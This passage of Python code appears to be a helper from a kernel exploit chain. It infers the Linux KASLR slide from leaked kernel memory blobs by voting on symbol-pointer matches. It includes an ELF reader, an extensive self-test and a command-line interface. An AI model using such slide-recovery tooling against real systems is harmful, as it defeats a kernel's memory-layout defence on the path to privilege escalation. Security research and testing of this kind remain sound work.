        lines.append("    slide 0x%08x  hits %-3d%s" % (slide, hits, mark))
    if info.get("best") is not None:
        lines.append("  best=0x%08x hits=%d second=%d ratio_ok=%s hits_ok=%s"
                     % (info["best"], info["best_hits"], info["second"],
                        info.get("ratio_ok"), info.get("hits_ok")))
    if info.get("distinct"):
        lines.append("  distinct symbols: %s" % ", ".join(
            "%s x%d" % (n, c) for n, c in info["distinct"]))
    if info.get("chunks"):
        for c in info["chunks"][:6]:
            lines.append("  kobject @+0x%03x kref=%d ktype=%s name=%s" % (
                c["off"], c["kref"], c["ktype"], c.get("name", "?")))
    lines.append("  -> %s (%s)%s" % (
        ("0x%08x" % info["best"]) if info.get("accepted") else "None",
        info.get("reason", ""),
        "" if info.get("confirmed") is None else
        " confirmed=%s" % info["confirmed"]))
    return "\n".join(lines)


# --------------------------------------------------------------------------
# optional .rodata reader (only used to prove name pointers in debug mode)
# --------------------------------------------------------------------------
class ImageReader(object):
    """Minimal ELF64 vmlinux reader: vaddr -> bytes, for a few sections."""

    _WANT = (".rodata", ".text", ".data")

    def __init__(self, path):
        fh = self.fh = open(path, "rb")
        hdr = fh.read(64)
        if hdr[:4] != b"\x7fELF" or hdr[4] != 2:
            raise ValueError("not an ELF64 file")
        shoff = struct.unpack_from("<Q", hdr, 0x28)[0]
        shentsize, shnum, shstrndx = struct.unpack_from("<HHH", hdr, 0x3a)
        fh.seek(shoff + shstrndx * shentsize)
        shstr = fh.read(shentsize)
        stroff = struct.unpack_from("<Q", shstr, 0x18)[0]
        self.sections = []
        for i in range(shnum):
            fh.seek(shoff + i * shentsize)
            sh = fh.read(shentsize)
            name_off = struct.unpack_from("<I", sh, 0)[0]
            addr, off, size = struct.unpack_from("<QQQ", sh, 0x10)
            fh.seek(stroff + name_off)
            name = fh.read(64).split(b"\x00", 1)[0].decode("latin-1")
            if name in self._WANT and size:
                self.sections.append((addr, off, size, name))

    def read(self, addr, n):
        for base, off, size, _name in self.sections:
            if base <= addr < base + size:
                self.fh.seek(off + (addr - base))
                return self.fh.read(min(n, base + size - addr))
        return None

    def __call__(self, addr, n):
        return self.read(addr, n)


def _try_reader():
    for p in ("/tmp/dbg/usr/lib/debug/boot/vmlinux-5.10.0-46-cloud-amd64",
              "/usr/lib/debug/boot/vmlinux-$(uname -r)",
              "/boot/vmlinux-5.10.0-46-cloud-amd64"):
        if os.path.exists(p):
            try:
                return ImageReader(p)
            except Exception:
                pass
    return None


def _load_names(path):
    names = {}
    with open(path) as fh:
        for line in fh:
            parts = line.split()
            if len(parts) < 3:
                continue
            try:
                addr = int(parts[0], 16)
            except ValueError:
                continue
            if addr >= KTEXT:
                names.setdefault(addr - KTEXT, parts[2])
    return names


# --------------------------------------------------------------------------
# self-test (tests (a)..(e) of the brief)
# --------------------------------------------------------------------------
GOOD = "/tmp/blob_cred2.bin"
GOOD_SLIDE = 0x1dc00000
NEGATIVES = ("/tmp/blob_base.bin", "/tmp/blob_big.bin", "/tmp/blob_cred.bin",
             "/tmp/blob_j42.bin", "/tmp/blob_out.bin", "/tmp/fc_blob.bin",
             "/tmp/gi.bin", "/root/nfs2root/experiments/perm_inst1_blob.bin")


def _random_kernel_blob(words, size=3840, residue=1, rng=None):
    rng = rng or random
    blob = bytearray(size)
    for i in range(words):
        off = residue + 8 * i
        if off + 8 > size:
            break
        struct.pack_into("<Q", blob, off, rng.randrange(WIN_LO, WIN_HI))
    return bytes(blob)


def selftest(good=GOOD, negatives=NEGATIVES, fp_trials=200, fp_words=400,
             robust_trials=200):
    ok = True
    reader = _try_reader()
    print("symbol table: %d symbols, zlib %d B, base85 %d chars" % (
        len(symtab()), SYMTAB_ZLEN, len("".join(SYMTAB_B85.split()))))
    print("vmlinux reader for .rodata strings: %s" % ("yes" if reader else "no"))

    # (a) good blob
    print("\n(a) ground-truth blob %s (expected slide 0x%08x)" % (good, GOOD_SLIDE))
    blob = open(good, "rb").read()
    slide, info = vote_slide2_ex(blob, reader=reader, debug=False)
    print("    -> 0x%08x" % slide if slide is not None else "    -> None")
    print("    in-window words %d, hits %d, second %d, margin %.1fx, shape %s"
          % (info["n_words"], info["best_hits"], info["second"],
             (info["best_hits"] / info["second"]) if info["second"] else float("inf"),
             [c.get("name", "?") for c in info["chunks"]]))
    # score at +-2 MiB must be 0/1
    r = info["residue"]
    sb = scoreboard(blob, r)
    print("    hits at 0x%08x=%d, at 0x%08x=%d, at 0x%08x=%d" % (
        GOOD_SLIDE, sb.get(GOOD_SLIDE, 0), GOOD_SLIDE + KSTEP, sb.get(GOOD_SLIDE + KSTEP, 0),
        GOOD_SLIDE - KSTEP, sb.get(GOOD_SLIDE - KSTEP, 0)))
    print("    distinct symbols: %s" % ", ".join(
        "%s x%d" % (n, c) for n, c in info["distinct"]))
    ok &= (slide == GOOD_SLIDE)

    # (b) negatives
    print("\n(b) no-false-accept on the other blobs")
    for p in negatives:
        if not os.path.exists(p):
            print("    %-46s MISSING" % p)
            continue
        b = open(p, "rb").read()
        s, i2 = vote_slide2_ex(b)
        print("    %-46s %5d B -> %-10s (%s)" % (
            p, len(b), "None" if s is None else "0x%08x" % s, i2["reason"]))
        ok &= (s is None)

    # (c) false-positive floor
    print("\n(c) false-positive floor: %d trials of %d random kernel-shaped words"
          % (fp_trials, fp_words))
    rng = random.Random(0xC0FFEE)
    acc = 0
    bests = collections.Counter()
    mx = 0
    for _ in range(fp_trials):
        b = _random_kernel_blob(fp_words, rng=rng)
        s, i3 = vote_slide2_ex(b, confirm=None)
        top = i3.get("top") or ((0, 0),)
        bests[top[0][1]] += 1
        mx = max(mx, top[0][1])
        if s is not None:
            acc += 1
            print("    FALSE ACCEPT 0x%08x hits=%d" % (s, top[0][1]))
    print("    accepts %d/%d, best-hit histogram %s, max %d (threshold %d)"
          % (acc, fp_trials, dict(sorted(bests.items())), mx, MIN_HITS))
    ok &= (acc == 0)

    # (d) translation invariance
    print("\n(d) translation: shift every in-window word by +2 MiB")
    r = info["residue"] if blob else 1
    mut = bytearray(blob)
    for o, q in list(_iter_words(blob, r, (WIN_LO, WIN_HI))):
        struct.pack_into("<Q", mut, o, q + KSTEP)
    s4 = vote_slide2(bytes(mut))
    print("    -> %s (expected 0x%08x)" % (
        "None" if s4 is None else "0x%08x" % s4, GOOD_SLIDE + KSTEP))
    ok &= (s4 == GOOD_SLIDE + KSTEP)

    # (e) robustness: keep a random fraction of the pointer words
    print("\n(e) robustness: keep a random fraction of the 38 in-window words")
    ptr = [o for o, _q in _iter_words(blob, r, (WIN_LO, WIN_HI))]
    rng = random.Random(4242)
    for keep in (1.0, 0.75, 0.5, 0.25):
        rc = 0
        hits = []
        for _ in range(robust_trials):
            m = bytearray(blob)
            for o in ptr:
                if rng.random() > keep:
                    m[o:o + 8] = b"\x00" * 8
            s5, i5 = vote_slide2_ex(bytes(m), confirm=None)
            hits.append(i5.get("best_hits", 0))
            if s5 == GOOD_SLIDE:
                rc += 1
        hits.sort()
        print("    keep %3d%%: accept %3d/%d  hits min %d med %d max %d" % (
            int(keep * 100), rc, robust_trials, hits[0], hits[len(hits) // 2], hits[-1]))
    # exact minimum number of genuine hits needed
    det = hits_detail(blob, r, GOOD_SLIDE)
    print("    genuine hits available: %d" % len(det))
    need = None
    for k in range(1, len(det) + 1):
        m = bytearray(len(blob))
        for o, _t, _n in det[:k]:
            m[o:o + 8] = blob[o:o + 8]
        if vote_slide2_ex(bytes(m), confirm=None)[0] == GOOD_SLIDE:
            need = k
            break
    print("    minimum genuine hits needed for a single window: %s" % need)
    ok &= (need is not None and need == MIN_HITS)
    print("\nRESULT: %s" % ("PASS" if ok else "FAIL"))
    return 0 if ok else 1


# --------------------------------------------------------------------------
# CLI
# --------------------------------------------------------------------------
def _main(argv):
    args = list(argv)
    debug = False
    union = False
    confirm = "auto"
    min_hits, ratio = MIN_HITS, MIN_RATIO
    paths = []
    i = 0
    while i < len(args):
        a = args[i]
        if a == "--debug":
            debug = True
        elif a == "--union":
            union = True
        elif a.startswith("--confirm="):
            confirm = a.split("=", 1)[1]
            confirm = None if confirm == "none" else confirm
        elif a.startswith("--min-hits="):
            min_hits = int(a.split("=", 1)[1], 0)
        elif a.startswith("--ratio="):
            ratio = int(a.split("=", 1)[1], 0)
        elif a == "--selftest":
            return selftest(*(args[i + 1:]))
        elif a == "--symtab-info":
            payload = _symtab_zbytes()
            print("symbols      : %d" % len(symtab()))
            print("first/last   : +0x%x .. +0x%x" % (symtab()[0], symtab()[-1]))
            print("zlib payload : %d B" % len(payload))
            print("base85       : %d chars (%.1f KiB source)" % (
                len("".join(SYMTAB_B85.split())),
                len("".join(SYMTAB_B85.split())) / 1024.0))
            print("sha256(zlib) : %s" % hashlib.sha256(payload).hexdigest())
            side = os.path.join(os.path.dirname(os.path.abspath(__file__)),
                                "slide2_symtab.bin")
            if os.path.exists(side):
                d = open(side, "rb").read()
                print("side file    : %s (%d B, sha256 %s, %s)" % (
                    side, len(d), hashlib.sha256(d).hexdigest()[:16],
                    "identical" if d == payload else "DIFFERENT"))
            return 0
        elif a == "--build-symtab":
            sm = args[i + 1] if i + 1 < len(args) and not args[i + 1].startswith("-") \
                else "/tmp/dbg/usr/lib/debug/boot/System.map-5.10.0-46-cloud-amd64"
            payload, b85, n = build_symtab(sm)
            side = os.path.join(os.path.dirname(os.path.abspath(__file__)),
                                "slide2_symtab.bin")
            with open(side, "wb") as fh:
                fh.write(payload)
            print("built from %s" % sm)
            print("symbols %d  zlib %d B  base85 %d chars -> %s" % (
                n, len(payload), len(b85), side))
            print("sha256(zlib) %s" % hashlib.sha256(payload).hexdigest())
            if b85 != "".join(SYMTAB_B85.split()):
                print("NOTE: embedded constant differs; refresh SYMTAB_B85 "
                      "with the payload below")
                for k in range(0, len(b85), 100):
                    print(b85[k:k + 100])
            return 0
        elif a in ("-h", "--help"):
            print(__doc__)
            return 0
        else:
            paths.append(a)
        i += 1
    if not paths:
        print(__doc__)
        return 2
    blobs = [open(p, "rb").read() for p in paths]
    reader = _try_reader()
    if union:
        slide, info = vote_union(blobs, min_hits=min_hits, ratio=ratio,
                                 confirm=confirm, reader=reader)
        print("union of %d windows -> %s" % (
            len(blobs), "None" if slide is None else "0x%08x" % slide))
        print(format_scoreboard(info))
        return 0 if slide is not None else 1
    rc = 0
    for p, b in zip(paths, blobs):
        if debug:
            print("== %s (%d B)" % (p, len(b)))
        slide, info = vote_slide2_ex(b, min_hits=min_hits, ratio=ratio,
                                     confirm=confirm, reader=reader,
                                     debug=debug)
        if not debug:
            print("%-46s %5d B -> %-10s (%s)" % (
                p, len(b), "None" if slide is None else "0x%08x" % slide,
                info["reason"]))
        if slide is None:
            rc = 1
    return rc


if __name__ == "__main__":
    sys.exit(_main(sys.argv[1:]))
